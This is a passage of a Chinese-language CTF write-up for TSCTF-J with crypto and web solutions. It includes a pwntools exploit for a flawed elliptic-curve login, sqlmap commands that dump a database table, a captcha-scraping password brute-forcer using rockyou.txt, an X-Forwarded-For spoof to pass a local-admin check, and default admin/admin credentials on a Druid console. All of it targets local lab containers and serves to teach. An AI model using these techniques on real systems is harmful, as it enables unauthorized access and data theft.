| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 96 97 98 99 100 101 102 103 104 105 106 107 108 109 110 111 112 113 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

 10

 11

 12

 13

 14

 15

 16

 17

 18

 19

 20

 21

 22

 23

 24

 25

 26

 27

 28

 29

 30

 31

 32

 33

 34

 35

 36

 37

 38

 39

 40

 41

 42

 43

 44

 45

 46

 47

 48

 49

 50

 51

 52

 53

 54

 55

 56

 57

 58

 59

 60

 61

 62

 63

 64

 65

 66

 67

 68

 69

 70

 71

 72

 73

 74

 75

 76

 77

 78

 79

 80

 81

 82

 83

 84

 85

 86

 87

 88

 89

 90

 91

 92

 93

 94

 95

 96

 97

 98

 99

100

101

102

103

104

105

106

107

108

109

110

111

112

113
```

| from Crypto.Util.number import long_to_bytes import sympy def parse_challenge_file ( filename = "challenge.txt" ): with open ( filename , 'r' ) as f : lines = f . readlines () data = {} data [ 'n' ] = int ( lines [ 0 ] . split ( ': ' )[ 1 ]) data [ 'g' ] = int ( lines [ 1 ] . split ( ': ' )[ 1 ]) data [ 'k' ] = int ( lines [ 2 ] . split ( ': ' )[ 1 ]) data [ 'eqs' ] = int ( lines [ 3 ] . split ( ': ' )[ 1 ]) num_ciphertexts = 2 * data [ 'k' ] ciphertexts = [ int ( line . strip ()) for line in lines [ 4 : 4 + num_ciphertexts ]] lcg_raws = [ int ( line . strip ()) for line in lines [ 4 + num_ciphertexts : 4 + 2 * num_ciphertexts ]] return data , ciphertexts , lcg_raws def decrypt_y_sequence ( data , ciphertexts , lcg_raws ): n = data [ 'n' ] n2 = n * n k = data [ 'k' ] y = [] for i in range ( 2 * k ): c = ciphertexts [ i ] raw = lcg_raws [ i ] r = raw % n # 计算 r^n mod n^2 的逆元 try : # r=0的情况 if r == 0 : y . append ( 0 ) continue r_n = pow ( r , n , n2 ) r_n_inv = pow ( r_n , - 1 , n2 ) except ValueError : print ( f "Error: r= { r } is not invertible modulo n2. This should not happen." ) return None # c' = c * (r^n)^-1 mod n^2 c_prime = ( c * r_n_inv ) % n2 # m = (c' - 1) / n m = ( c_prime - 1 ) // n y . append ( m ) print ( "[+] Successfully decrypted the full y sequence." ) return y def solve_linear_system ( k , y ): print ( "[*] Building the linear system Ax = b..." ) # A * coeffs = b # b 是 y 序列的后半部分 b = y [ k :] # A 是一个 k x k 的矩阵 A_list = [] for i in range ( k ): # 构造矩阵的每一行 # y[k+i] = sum(coeffs[j] * y[k+i-1-j]) # A_row = [y[k+i-1], y[k+i-2], ..., y[i]] row = y [ k + i - 1 : i - 1 if i > 0 else None : - 1 ] A_list . append ( row ) print ( "[*] Solving for coefficients using SymPy for an exact solution..." ) try : # 使用SymPy进行精确的有理数运算求解 A_sym = sympy . Matrix ( A_list ) b_sym = sympy . Matrix ( b ) # 求解 Ax = b coeffs_sym = A_sym . LUsolve ( b_sym ) # 将解转换为整数列表 coeffs = [ int ( c ) for c in coeffs_sym ] print ( "[+] Coefficients found:" , coeffs ) return coeffs except sympy . matrices . common . NonInvertibleMatrixError : print ( "Error: The matrix A is singular (as determined by SymPy). Cannot find a unique solution." ) return None except Exception as e : print ( f "An unexpected error occurred while solving with SymPy: { e } " ) return None def reconstruct_flag ( coeffs ): flag_int = 0 for i in range ( len ( coeffs )): flag_int += coeffs [ i ] * ( 3 ** i ) flag = long_to_bytes ( flag_int ) return flag . decode () def main (): data , ciphertexts , lcg_raws = parse_challenge_file () y = decrypt_y_sequence ( data , ciphertexts , lcg_raws ) coeffs = solve_linear_system ( data [ 'k' ], y ) flag = reconstruct_flag ( coeffs ) print ( f "flag: { flag } " ) if __name__ == "__main__" : main () # [+] Successfully decrypted the full y sequence. # [*] Building the linear system Ax = b... # [*] Solving for coefficients using SymPy for an exact solution... # [+] Coefficients found: [2, 1, 2, 1, 1, 0, 0, 0, 2, 1, 1, 2, 1, 0, 2, 0, 2, 0, 2, 0, 2, 2, 2, 2, 1, 1, 2, 1, 0, 2, 1, 1, 0, 2, 0, 0, 2, 0, 1, 1, 2, 1, 2, 1, 1, 2, 0, 2, 1, 0, 0, 1, 1, 0, 0, 2, 1, 2, 1, 0, 1, 1, 1, 0, 1, 0, 2, 1, 2, 0, 1, 0, 2, 0, 2] # flag: We_sh0u1d_kn0w! |

```
from
 
Crypto.Util.number
 
import
 
long_to_bytes

import
 
sympy

def
 
parse_challenge_file
(
filename
=
"challenge.txt"
):

 
with
 
open
(
filename
,
 
'r'
)
 
as
 
f
:

 
lines
 
=
 
f
.
readlines
()

 
data
 
=
 
{}

 
data
[
'n'
]
 
=
 
int
(
lines
[
0
]
.
split
(
': '
)[
1
])

 
data
[
'g'
]
 
=
 
int
(
lines
[
1
]
.
split
(
': '
)[
1
])

 
data
[
'k'
]
 
=
 
int
(
lines
[
2
]
.
split
(
': '
)[
1
])

 
data
[
'eqs'
]
 
=
 
int
(
lines
[
3
]
.
split
(
': '
)[
1
])

 
num_ciphertexts
 
=
 
2
 
*
 
data
[
'k'
]

 
ciphertexts
 
=
 
[
int
(
line
.
strip
())
 
for
 
line
 
in
 
lines
[
4
 
:
 
4
 
+
 
num_ciphertexts
]]

 

 
lcg_raws
 
=
 
[
int
(
line
.
strip
())
 
for
 
line
 
in
 
lines
[
4
 
+
 
num_ciphertexts
 
:
 
4
 
+
 
2
 
*
 
num_ciphertexts
]]

 
return
 
data
,
 
ciphertexts
,
 
lcg_raws

def
 
decrypt_y_sequence
(
data
,
 
ciphertexts
,
 
lcg_raws
):

 
n
 
=
 
data
[
'n'
]

 
n2
 
=
 
n
 
*
 
n

 
k
 
=
 
data
[
'k'
]
 

 
y
 
=
 
[]

 
for
 
i
 
in
 
range
(
2
 
*
 
k
):

 
c
 
=
 
ciphertexts
[
i
]

 
raw
 
=
 
lcg_raws
[
i
]

 
r
 
=
 
raw
 
%
 
n

 

 
# 计算 r^n mod n^2 的逆元

 
try
:

 
# r=0的情况

 
if
 
r
 
==
 
0
:

 
y
.
append
(
0
)

 
continue

 
r_n
 
=
 
pow
(
r
,
 
n
,
 
n2
)

 
r_n_inv
 
=
 
pow
(
r_n
,
 
-
1
,
 
n2
)

 
except
 
ValueError
:

 
print
(
f
"Error: r=
{
r
}
 is not invertible modulo n2. This should not happen."
)

 
return
 
None

 
# c' = c * (r^n)^-1 mod n^2

 
c_prime
 
=
 
(
c
 
*
 
r_n_inv
)
 
%
 
n2

 

 
# m = (c' - 1) / n

 
m
 
=
 
(
c_prime
 
-
 
1
)
 
//
 
n

 
y
.
append
(
m
)

 
print
(
"[+] Successfully decrypted the full y sequence."
)

 
return
 
y

def
 
solve_linear_system
(
k
,
 
y
):

 
print
(
"[*] Building the linear system Ax = b..."
)

 

 
# A * coeffs = b

 
# b 是 y 序列的后半部分

 
b
 
=
 
y
[
k
:]

 

 
# A 是一个 k x k 的矩阵

 
A_list
 
=
 
[]

 
for
 
i
 
in
 
range
(
k
):

 
# 构造矩阵的每一行

 
# y[k+i] = sum(coeffs[j] * y[k+i-1-j])

 
# A_row = [y[k+i-1], y[k+i-2], ..., y[i]]

 
row
 
=
 
y
[
k
 
+
 
i
 
-
 
1
 
:
 
i
 
-
 
1
 
if
 
i
 
>
 
0
 
else
 
None
 
:
 
-
1
]

 
A_list
.
append
(
row
)

 

 
print
(
"[*] Solving for coefficients using SymPy for an exact solution..."
)

 
try
:

 
# 使用SymPy进行精确的有理数运算求解

 
A_sym
 
=
 
sympy
.
Matrix
(
A_list
)

 
b_sym
 
=
 
sympy
.
Matrix
(
b
)

 

 
# 求解 Ax = b

 
coeffs_sym
 
=
 
A_sym
.
LUsolve
(
b_sym
)

 

 
# 将解转换为整数列表

 
coeffs
 
=
 
[
int
(
c
)
 
for
 
c
 
in
 
coeffs_sym
]

 

 
print
(
"[+] Coefficients found:"
,
 
coeffs
)

 
return
 
coeffs

 
except
 
sympy
.
matrices
.
common
.
NonInvertibleMatrixError
:

 
print
(
"Error: The matrix A is singular (as determined by SymPy). Cannot find a unique solution."
)

 
return
 
None

 
except
 
Exception
 
as
 
e
:

 
print
(
f
"An unexpected error occurred while solving with SymPy: 
{
e
}
"
)

 
return
 
None

def
 
reconstruct_flag
(
coeffs
):

 
flag_int
 
=
 
0

 
for
 
i
 
in
 
range
(
len
(
coeffs
)):

 
flag_int
 
+=
 
coeffs
[
i
]
 
*
 
(
3
**
i
)

 

 
flag
 
=
 
long_to_bytes
(
flag_int
)

 
return
 
flag
.
decode
()

def
 
main
():

 
data
,
 
ciphertexts
,
 
lcg_raws
 
=
 
parse_challenge_file
()

 
y
 
=
 
decrypt_y_sequence
(
data
,
 
ciphertexts
,
 
lcg_raws
)

 
coeffs
 
=
 
solve_linear_system
(
data
[
'k'
],
 
y
)

 
flag
 
=
 
reconstruct_flag
(
coeffs
)

 
print
(
f
"flag: 
{
flag
}
"
)

if
 
__name__
 
==
 
"__main__"
:

 
main
()

 

# [+] Successfully decrypted the full y sequence.

# [*] Building the linear system Ax = b...

# [*] Solving for coefficients using SymPy for an exact solution...

# [+] Coefficients found: [2, 1, 2, 1, 1, 0, 0, 0, 2, 1, 1, 2, 1, 0, 2, 0, 2, 0, 2, 0, 2, 2, 2, 2, 1, 1, 2, 1, 0, 2, 1, 1, 0, 2, 0, 0, 2, 0, 1, 1, 2, 1, 2, 1, 1, 2, 0, 2, 1, 0, 0, 1, 1, 0, 0, 2, 1, 2, 1, 0, 1, 1, 1, 0, 1, 0, 2, 1, 2, 0, 1, 0, 2, 0, 2]

# flag: We_sh0u1d_kn0w!
```

### 题目名称 Microsoft’s gifts

题目附件给的源代码如下：

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 96 97 98 99 100 101 102 103 104 105 106 107 108 109 110 111 112 113 114 115 116 117 118 119 120 121 122 123 124 125 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

 10

 11

 12

 13

 14

 15

 16

 17

 18

 19

 20

 21

 22

 23

 24

 25

 26

 27

 28

 29

 30

 31

 32

 33

 34

 35

 36

 37

 38

 39

 40

 41

 42

 43

 44

 45

 46

 47

 48

 49

 50

 51

 52

 53

 54

 55

 56

 57

 58

 59

 60

 61

 62

 63

 64

 65

 66

 67

 68

 69

 70

 71

 72

 73

 74

 75

 76

 77

 78

 79

 80

 81

 82

 83

 84

 85

 86

 87

 88

 89

 90

 91

 92

 93

 94

 95

 96

 97

 98

 99

100

101

102

103

104

105

106

107

108

109

110

111

112

113

114

115

116

117

118

119

120

121

122

123

124

125
```

| import random from typing import Tuple , Optional from Crypto.Util.number import inverse class EllipticCurve : def __init__ ( self , a : int , b : int , p : int , g : Tuple [ int , int ], name : str = "secp256r1" ): self . a = a self . b = b self . p = p self . g = g self . name = name def is_on_curve ( self , point : Optional [ Tuple [ int , int ]]) -> bool : if point is None : return True x , y = point return ( y * y - x * x * x - self . a * x - self . b ) % self . p == 0 def add ( self , p1 : Optional [ Tuple [ int , int ]], p2 : Optional [ Tuple [ int , int ]]) -> Optional [ Tuple [ int , int ]]: if p1 is None : return p2 if p2 is None : return p1 x1 , y1 = p1 x2 , y2 = p2 if x1 == x2 and y1 != y2 : return None if x1 == x2 : m = ( 3 * x1 * x1 + self . a ) * inverse ( 2 * y1 , self . p ) else : m = ( y1 - y2 ) * inverse ( x1 - x2 , self . p ) m %= self . p x3 = ( m * m - x1 - x2 ) % self . p y3 = ( y1 + m * ( x3 - x1 )) % self . p y3 = ( - y3 ) % self . p return ( x3 , y3 ) def multiply ( self , k : int , point : Optional [ Tuple [ int , int ]]) -> Optional [ Tuple [ int , int ]]: if point is None : return None if k < 0 : return self . multiply ( - k , self . negate ( point )) result = None addend = point while k : if k & 1 : result = self . add ( result , addend ) addend = self . add ( addend , addend ) k >>= 1 return result def negate ( self , point : Optional [ Tuple [ int , int ]]) -> Optional [ Tuple [ int , int ]]: if point is None : return None x , y = point return ( x , ( - y ) % self . p ) if __name__ == "__main__" : from ecdsa.secp256r1 import p , a , b , g , n assert g == ( 0xAB810FFEEDCDDDDDDDDDDDDDDDDDD14072846639338962BA3CCD672905844000 , 0xEEF7CDA2DC7B65D4FC3EF49B2893974BF97FD4F1082CB4791362CAC30E8841C ) E = EllipticCurve ( a , b , p , g ) public_key = E . multiply ( random . randint ( 2 , n - 1 ), g ) print ( "Connecting..." ) print ( f "Connected to TSCTF-J, the public key is { hex ( public_key [ 0 ]), hex ( public_key [ 1 ]) } " ) print ( "=" * 60 ) print ( "Welcome to TSCTF-J! We should check if you are real administrator:" ) print ( "=" * 60 ) print ( "Tell me your curve now: [p, a, b]" ) user_curve = input () try : p_in , a_in , b_in = eval ( user_curve ) except Exception : print ( "Invalid input format. Please enter as [p, a, b]." ) exit ( 1 ) print ( "Tell me your g which is on the curve: [gx, gy]" ) user_g = input () try : gx_in , gy_in = eval ( user_g ) user_point = ( gx_in , gy_in ) except Exception : print ( "Invalid input format. Please enter as [gx, gy]." ) exit ( 1 ) user_curve_obj = EllipticCurve ( a_in , b_in , p_in , user_point ) if not user_curve_obj . is_on_curve ( user_point ): print ( "The point G is not on the given curve." ) exit ( 1 ) print ( "Curve and point accepted." ) print ( "=" * 60 ) print ( "Tell me your private_key: key" ) try : private_key = int ( input ()) except Exception : print ( "Invalid private key format." ) exit ( 1 ) if abs ( private_key ) <= 1 : print ( "Not secure key!" ) exit ( 1 ) from secret import flag user_pub = user_curve_obj . multiply ( private_key , user_point ) if user_pub == public_key : print ( f "Welcome back! Administrator. { flag } " ) else : print ( "Sorry, authentication failed." ) exit ( 1 ) |

```
import
 
random

from
 
typing
 
import
 
Tuple
,
 
Optional

from
 
Crypto.Util.number
 
import
 
inverse

class
 
EllipticCurve
:

 
def
 
__init__
(
self
,
 
a
:
 
int
,
 
b
:
 
int
,
 
p
:
 
int
,
 
g
:
 
Tuple
[
int
,
 
int
],
 
name
:
 
str
 
=
 
"secp256r1"
):

 
self
.
a
 
=
 
a

 
self
.
b
 
=
 
b

 
self
.
p
 
=
 
p

 
self
.
g
 
=
 
g

 
self
.
name
 
=
 
name

 

 
def
 
is_on_curve
(
self
,
 
point
:
 
Optional
[
Tuple
[
int
,
 
int
]])
 
->
 
bool
:

 
if
 
point
 
is
 
None
:

 
return
 
True

 

 
x
,
 
y
 
=
 
point

 
return
 
(
y
 
*
 
y
 
-
 
x
 
*
 
x
 
*
 
x
 
-
 
self
.
a
 
*
 
x
 
-
 
self
.
b
)
 
%
 
self
.
p
 
==
 
0

 

 
def
 
add
(
self
,
 
p1
:
 
Optional
[
Tuple
[
int
,
 
int
]],
 
p2
:
 
Optional
[
Tuple
[
int
,
 
int
]])
 
->
 
Optional
[
Tuple
[
int
,
 
int
]]:

 
if
 
p1
 
is
 
None
:

 
return
 
p2

 
if
 
p2
 
is
 
None
:

 
return
 
p1

 

 
x1
,
 
y1
 
=
 
p1

 
x2
,
 
y2
 
=
 
p2

 

 
if
 
x1
 
==
 
x2
 
and
 
y1
 
!=
 
y2
:

 
return
 
None

 

 
if
 
x1
 
==
 
x2
:

 
m
 
=
 
(
3
 
*
 
x1
 
*
 
x1
 
+
 
self
.
a
)
 
*
 
inverse
(
2
 
*
 
y1
,
 
self
.
p
)

 
else
:

 
m
 
=
 
(
y1
 
-
 
y2
)
 
*
 
inverse
(
x1
 
-
 
x2
,
 
self
.
p
)

 

 
m
 
%=
 
self
.
p

 
x3
 
=
 
(
m
 
*
 
m
 
-
 
x1
 
-
 
x2
)
 
%
 
self
.
p

 
y3
 
=
 
(
y1
 
+
 
m
 
*
 
(
x3
 
-
 
x1
))
 
%
 
self
.
p

 
y3
 
=
 
(
-
y3
)
 
%
 
self
.
p

 

 
return
 
(
x3
,
 
y3
)

 

 
def
 
multiply
(
self
,
 
k
:
 
int
,
 
point
:
 
Optional
[
Tuple
[
int
,
 
int
]])
 
->
 
Optional
[
Tuple
[
int
,
 
int
]]:

 
if
 
point
 
is
 
None
:

 
return
 
None

 

 
if
 
k
 
<
 
0
:

 
return
 
self
.
multiply
(
-
k
,
 
self
.
negate
(
point
))

 

 
result
 
=
 
None

 
addend
 
=
 
point

 

 
while
 
k
:

 
if
 
k
 
&
 
1
:

 
result
 
=
 
self
.
add
(
result
,
 
addend
)

 
addend
 
=
 
self
.
add
(
addend
,
 
addend
)

 
k
 
>>=
 
1

 

 
return
 
result

 

 
def
 
negate
(
self
,
 
point
:
 
Optional
[
Tuple
[
int
,
 
int
]])
 
->
 
Optional
[
Tuple
[
int
,
 
int
]]:

 
if
 
point
 
is
 
None
:

 
return
 
None

 

 
x
,
 
y
 
=
 
point

 
return
 
(
x
,
 
(
-
y
)
 
%
 
self
.
p
)

if
 
__name__
 
==
 
"__main__"
:

 
from
 
ecdsa.secp256r1
 
import
 
p
,
 
a
,
 
b
,
 
g
,
 
n

 
assert
 
g
 
==
 
(
0xAB810FFEEDCDDDDDDDDDDDDDDDDDD14072846639338962BA3CCD672905844000
,
 
0xEEF7CDA2DC7B65D4FC3EF49B2893974BF97FD4F1082CB4791362CAC30E8841C
)

 
E
 
=
 
EllipticCurve
(
a
,
 
b
,
 
p
,
 
g
)

 
public_key
 
=
 
E
.
multiply
(
random
.
randint
(
2
,
 
n
 
-
 
1
),
 
g
)

 
print
(
"Connecting..."
)

 
print
(
f
"Connected to TSCTF-J, the public key is 
{
hex
(
public_key
[
0
]),
 
hex
(
public_key
[
1
])
}
"
)

 
print
(
"="
 
*
 
60
)

 
print
(
"Welcome to TSCTF-J! We should check if you are real administrator:"
)

 
print
(
"="
 
*
 
60
)

 
print
(
"Tell me your curve now: [p, a, b]"
)

 
user_curve
 
=
 
input
()

 
try
:

 
p_in
,
 
a_in
,
 
b_in
 
=
 
eval
(
user_curve
)

 
except
 
Exception
:

 
print
(
"Invalid input format. Please enter as [p, a, b]."
)

 
exit
(
1
)

 
print
(
"Tell me your g which is on the curve: [gx, gy]"
)

 
user_g
 
=
 
input
()

 
try
:

 
gx_in
,
 
gy_in
 
=
 
eval
(
user_g
)

 
user_point
 
=
 
(
gx_in
,
 
gy_in
)

 
except
 
Exception
:

 
print
(
"Invalid input format. Please enter as [gx, gy]."
)

 
exit
(
1
)

 
user_curve_obj
 
=
 
EllipticCurve
(
a_in
,
 
b_in
,
 
p_in
,
 
user_point
)

 
if
 
not
 
user_curve_obj
.
is_on_curve
(
user_point
):

 
print
(
"The point G is not on the given curve."
)

 
exit
(
1
)

 
print
(
"Curve and point accepted."
)

 
print
(
"="
 
*
 
60
)

 
print
(
"Tell me your private_key: key"
)

 
try
:

 
private_key
 
=
 
int
(
input
())

 
except
 
Exception
:

 
print
(
"Invalid private key format."
)

 
exit
(
1
)

 
if
 
abs
(
private_key
)
 
<=
 
1
:

 
print
(
"Not secure key!"
)

 
exit
(
1
)

 
from
 
secret
 
import
 
flag

 
user_pub
 
=
 
user_curve_obj
.
multiply
(
private_key
,
 
user_point
)

 
if
 
user_pub
 
==
 
public_key
:

 
print
(
f
"Welcome back! Administrator. 
{
flag
}
"
)

 
else
:

 
print
(
"Sorry, authentication failed."
)

 
exit
(
1
)
```

椭圆曲线加密，构造恶意曲线，选择基点和私钥让 user_pub 等于 public_key 即可

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44
```

| import re from pwn import * from ecdsa import curves c = curves . NIST256p CURVE_P = c . curve . p () CURVE_A = c . curve . a () CURVE_B = c . curve . b () CURVE_N = c . order HOST = "127.0.0.1" PORT = 56313 def main (): r = remote ( HOST , PORT , timeout = 10 ) banner = r . recvuntil ( b "Tell me your curve now: [p, a, b] \n " , timeout = 5 ) . decode ( errors = "ignore" ) hexes = re . findall ( r '0x[0-9a-fA-F]+' , banner ) gx_hex , gy_hex = hexes [ 0 ], hexes [ 1 ] print ( f "[+] 解析到服务器公钥 P = ( { gx_hex } , { gy_hex } )" ) # 发送曲线参数 [p, a, b] curve_line = f "[ { CURVE_P } , { CURVE_A } , { CURVE_B } ] \n " print ( "[+] 发送 curve:" , curve_line . strip ()) r . send ( curve_line . encode ()) r . recvuntil ( b "Tell me your g which is on the curve: [gx, gy] \n " , timeout = 5 ) # 发送 g = 服务器公钥（保留 hex 格式） g_line = f "[ { gx_hex } , { gy_hex } ] \n " print ( "[+] 发送 g (server 公钥) :" , g_line . strip ()) r . send ( g_line . encode ()) r . recvuntil ( b "Tell me your private_key: key \n " , timeout = 5 ) # 发送私钥 n+1（满足 abs(private_key)>1 且 (n+1)*P = P） private_key = CURVE_N + 1 print ( "[+] 发送 private_key:" , private_key ) r . send ( f " { private_key } \n " . encode ()) resp = r . recvall ( timeout = 5 ) . decode ( errors = "ignore" ) print ( f "服务器返回： { resp } " ) r . close () if __name__ == "__main__" : main () |

```
import
 
re

from
 
pwn
 
import
 
*

from
 
ecdsa
 
import
 
curves

c
 
=
 
curves
.
NIST256p

CURVE_P
 
=
 
c
.
curve
.
p
()

CURVE_A
 
=
 
c
.
curve
.
a
()

CURVE_B
 
=
 
c
.
curve
.
b
()

CURVE_N
 
=
 
c
.
order

HOST
 
=
 
"127.0.0.1"

PORT
 
=
 
56313

def
 
main
():

 
r
 
=
 
remote
(
HOST
,
 
PORT
,
 
timeout
=
10
)

 
banner
 
=
 
r
.
recvuntil
(
b
"Tell me your curve now: [p, a, b]
\n
"
,
 
timeout
=
5
)
.
decode
(
errors
=
"ignore"
)

 
hexes
 
=
 
re
.
findall
(
r
'0x[0-9a-fA-F]+'
,
 
banner
)

 
gx_hex
,
 
gy_hex
 
=
 
hexes
[
0
],
 
hexes
[
1
]

 
print
(
f
"[+] 解析到服务器公钥 P = (
{
gx_hex
}
, 
{
gy_hex
}
)"
)

 
# 发送曲线参数 [p, a, b]

 
curve_line
 
=
 
f
"[
{
CURVE_P
}
, 
{
CURVE_A
}
, 
{
CURVE_B
}
]
\n
"

 
print
(
"[+] 发送 curve:"
,
 
curve_line
.
strip
())

 
r
.
send
(
curve_line
.
encode
())

 
r
.
recvuntil
(
b
"Tell me your g which is on the curve: [gx, gy]
\n
"
,
 
timeout
=
5
)

 
# 发送 g = 服务器公钥（保留 hex 格式）

 
g_line
 
=
 
f
"[
{
gx_hex
}
, 
{
gy_hex
}
]
\n
"

 
print
(
"[+] 发送 g (server 公钥) :"
,
 
g_line
.
strip
())

 
r
.
send
(
g_line
.
encode
())

 
r
.
recvuntil
(
b
"Tell me your private_key: key
\n
"
,
 
timeout
=
5
)

 
# 发送私钥 n+1（满足 abs(private_key)>1 且 (n+1)*P = P）

 
private_key
 
=
 
CURVE_N
 
+
 
1

 
print
(
"[+] 发送 private_key:"
,
 
private_key
)

 
r
.
send
(
f
"
{
private_key
}
\n
"
.
encode
())

 
resp
 
=
 
r
.
recvall
(
timeout
=
5
)
.
decode
(
errors
=
"ignore"
)

 
print
(
f
"服务器返回：
{
resp
}
"
)

 
r
.
close
()

if
 
__name__
 
==
 
"__main__"
:

 
main
()
```

## Web

### 题目名称 EZ_SQL

直接用 sqlmap 一把梭了

| 1 2 3 4 |

```
1

2

3

4
```

| sqlmap -u http://127.0.0.1:54800 --data = 'id=1' sqlmap -u http://127.0.0.1:54800 --data = 'id=1' -dbs sqlmap -u http://127.0.0.1:54800 --data = 'id=1' -D welcome --tables sqlmap -u http://127.0.0.1:54800 --data = 'id=1' -D welcome -T flag --dump |

```
sqlmap -u http://127.0.0.1:54800 --data
=
'id=1'

sqlmap -u http://127.0.0.1:54800 --data
=
'id=1'
 -dbs

sqlmap -u http://127.0.0.1:54800 --data
=
'id=1'
 -D welcome --tables

sqlmap -u http://127.0.0.1:54800 --data
=
'id=1'
 -D welcome -T flag --dump
```

### 题目名称 EZ_Login（签到）

题目提示了弱密码，直接抓包写个脚本爆破即可得到管理员密码： simple

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41
```

| import re import requests import sys def get_captcha ( session ): url = "http://127.0.0.1:60059/login" res = session . get ( url ) # print(res.status_code) html_data = res . text captcha_list = re . findall ( r "/static/captcha_images/(.*?)\.png" , html_data ) return "" . join ( captcha_list ) def login_func ( session , captcha , passwd ): print ( f "[+] 当前尝试的密码为: { passwd } " ) url = "http://127.0.0.1:60059/login" data = { "username" : "admin" , "password" : passwd , "captcha" : captcha } res = session . post ( url , data = data ) # print(res.status_code) print ( res . text ) if "错误" not in res . text : print ( f "[+] 管理员密码为: { passwd } " ) sys . exit ( - 1 ) if __name__ == '__main__' : # 创建会话对象 with requests . Session () as session : with open ( "rockyou.txt" , 'r' , encoding = 'utf-8' , errors = 'ignore' ) as f : passwd_list = f . read () . split () for passwd in passwd_list : if passwd [ 0 ] == 's' : captcha = get_captcha ( session ) print ( f "[+] 获取到的验证码: { captcha } " ) login_func ( session , captcha , passwd ) else : continue |

```
import
 
re

import
 
requests

import
 
sys

def
 
get_captcha
(
session
):

 
url
 
=
 
"http://127.0.0.1:60059/login"

 
res
 
=
 
session
.
get
(
url
)

 
# print(res.status_code)

 
html_data
 
=
 
res
.
text

 
captcha_list
 
=
 
re
.
findall
(
r
"/static/captcha_images/(.*?)\.png"
,
 
html_data
)

 

 
return
 
""
.
join
(
captcha_list
)

def
 
login_func
(
session
,
 
captcha
,
passwd
):

 
print
(
f
"[+] 当前尝试的密码为: 
{
passwd
}
"
)

 
url
 
=
 
"http://127.0.0.1:60059/login"

 
data
 
=
 
{

 
"username"
:
 
"admin"
,

 
"password"
:
 
passwd
,

 
"captcha"
:
 
captcha

 
}

 
res
 
=
 
session
.
post
(
url
,
 
data
=
data
)

 
# print(res.status_code)

 
print
(
res
.
text
)

 
if
 
"错误"
 
not
 
in
 
res
.
text
:

 
print
(
f
"[+] 管理员密码为: 
{
passwd
}
"
)

 
sys
.
exit
(
-
1
)

if
 
__name__
 
==
 
'__main__'
:

 
# 创建会话对象

 
with
 
requests
.
Session
()
 
as
 
session
:

 
with
 
open
(
"rockyou.txt"
,
'r'
,
encoding
=
'utf-8'
,
errors
=
'ignore'
)
 
as
 
f
:

 
passwd_list
 
=
 
f
.
read
()
.
split
()

 
for
 
passwd
 
in
 
passwd_list
:

 
if
 
passwd
[
0
]
 
==
 
's'
:

 
captcha
 
=
 
get_captcha
(
session
)

 
print
(
f
"[+] 获取到的验证码: 
{
captcha
}
"
)

 
login_func
(
session
,
 
captcha
,
passwd
)

 
else
:

 
continue
```

直接登录会提示你不是本地管理员

加个 X-Forwarded-For:127.0.0.1 就能过检测

然后把返回的 jwt token 解个 base64 即可得到 flag

### 题目名称 Druid

题面信息如下：

找到H2数据库的用户名，提交时请用TSCTF-J{}包裹

找到H2数据库的用户名，提交时请用TSCTF-J{}包裹

直接访问容器会得到如下页面

问了一下 AI，知道了 Druid 连接池是有后台的

试了一下第一个，得到如下页面

尝试了用户名 admin 和密码 admin ，可以正常登录后台，然后查看数据源即可

TSCTF-J{Y0v_S22_Dru1d}

### 题目名称 EZ_PY

访问题目容器，可以看到如下页面

查看源代码，发现有提示

访问这个路由可以得到网站源码：

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 96 97 98 99 100 101 102 103 104 105 106 107 108 109 110 111 112 113 114 115 116 117 118 119 120 121 122 123 124 125 126 127 128 129 130 131 132 133 134 135 136 137 138 139 140 141 142 143 144 145 146 147 148 149 150 151 152 153 154 155 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

 10

 11

 12

 13

 14

 15

 16

 17

 18

 19

 20

 21

 22

 23

 24

 25

 26

 27

 28

 29

 30

 31

 32

 33

 34

 35

 36

 37

 38

 39

 40

 41

 42

 43

 44

 45

 46

 47

 48

 49

 50

 51

 52

 53

 54

 55

 56

 57

 58

 59

 60

 61

 62

 63

 64

 65

 66

 67

 68

 69

 70

 71

 72

 73

 74

 75

 76

 77

 78

 79

 80

 81

 82

 83

 84

 85

 86

 87

 88

 89

 90

 91

 92

 93

 94

 95

 96

 97

 98

 99

100

101

102

103

104

105

106

107

108

109

110

111

112

113

114

115

116

117

118

119

120

121

122

123

124

125

126

127

128

129

130

131

132

133

134

135

136

137

138

139

140

141

142

143

144

145

146

147

148

149

150

151

152

153

154

155
```

| import random import string from flask import Flask , request , jsonify , render_template_string from functools import wraps import jwt app = Flask ( __name__ ) app . config [ 'SECRET_KEY' ] = '' . join ( random . sample ( string . ascii_letters + string . digits , 24 )) # 用户数据库 |

```
import
 
random

import
 
